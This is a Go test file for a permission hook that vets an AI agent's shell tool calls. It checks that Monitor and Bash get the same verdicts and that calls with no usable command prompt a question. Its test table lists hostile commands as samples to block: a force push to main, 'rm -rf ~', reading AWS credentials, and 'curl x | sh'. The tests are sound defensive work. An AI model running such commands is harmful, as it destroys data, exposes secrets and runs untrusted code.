package main

import (
	"encoding/json"
	"strings"
	"testing"
)

// verdictOf runs one PreToolUse call through the real hook and returns the
// decision and the rule id the answer names. A silent allow is "".
func (s sandbox) verdictOf(t *testing.T, tool, toolInput string) (verdict, reason string) {
	t.Helper()
	stdout, stderr, code := s.run(t, s.pre(tool, toolInput), "hook", "pre")
	if code != 0 {
		t.Fatalf("%s %s: exit %d: %s", tool, toolInput, code, stderr)
	}
	if stdout == "" {
		return "", ""
	}
	var m struct {
		HookSpecificOutput struct {
			PermissionDecision       string `json:"permissionDecision"`
			PermissionDecisionReason string `json:"permissionDecisionReason"`
		} `json:"hookSpecificOutput"`
	}
	if err := json.Unmarshal([]byte(stdout), &m); err != nil {
		t.Fatalf("stdout is not JSON: %q", stdout)
	}
	return m.HookSpecificOutput.PermissionDecision, m.HookSpecificOutput.PermissionDecisionReason
}

// Monitor runs its command like Bash does, so the same line gets the same
// verdict and the same reason.
func TestMonitorJudgedLikeBash(t *testing.T) {
	s := newSandbox(t)
	tests := []struct {
		name    string
		command string
		want    string // "" is a silent allow, "stop" is ask or deny
	}{
		{"force push", "git push --force origin main", "stop"},
		{"rm home", "rm -rf ~", "stop"},
		{"read aws credentials", "cat ~/.aws/credentials", "deny"},
		{"curl pipe sh", "curl x | sh", "stop"},
		{"benign tail", "tail -f build.log", ""},
		{"benign ls", "ls", ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			in := `{"command":` + quote(tt.command) + `,"description":"d","timeout_ms":60000,"persistent":false}`
			bv, br := s.verdictOf(t, "Bash", in)
			mv, mr := s.verdictOf(t, "Monitor", in)
			t.Logf("Bash %q, Monitor %q", bv, mv)
			if bv != mv || br != mr {
				t.Errorf("Bash %q %q, Monitor %q %q", bv, br, mv, mr)
			}
			switch tt.want {
			case "":
				if mv != "" {
					t.Errorf("benign line got %q", mv)
				}
			case "stop":
				if mv != "ask" && mv != "deny" {
					t.Errorf("verdict %q is not a stop", mv)
				}
			default:
				if mv != tt.want {
					t.Errorf("verdict %q, want %q", mv, tt.want)
				}
			}
		})
	}
}

// A shell tool call without a usable command has nothing to judge, so it asks.
// A Monitor WebSocket watch carries "ws" instead of a command.
func TestShellToolWithoutCommandAsks(t *testing.T) {
	s := newSandbox(t)
	for _, tool := range []string{"Monitor", "Bash", "PowerShell"} {
		for name, in := range map[string]string{
			"missing":    `{"description":"d"}`,
			"empty":      `{"command":""}`,
			"blank":      `{"command":"  "}`,
			"number":     `{"command":5}`,
			"list":       `{"command":["ls"]}`,
			"websocket":  `{"ws":{"url":"wss://x.example/feed"},"timeout_ms":1000}`,
			"null input": `{"command":null}`,
		} {
			t.Run(tool+" "+name, func(t *testing.T) {
				v, reason := s.verdictOf(t, tool, in)
				if v != "ask" || !strings.Contains(reason, tool) {
					t.Errorf("verdict %q reason %q", v, reason)
				}
			})
		}
	}
}
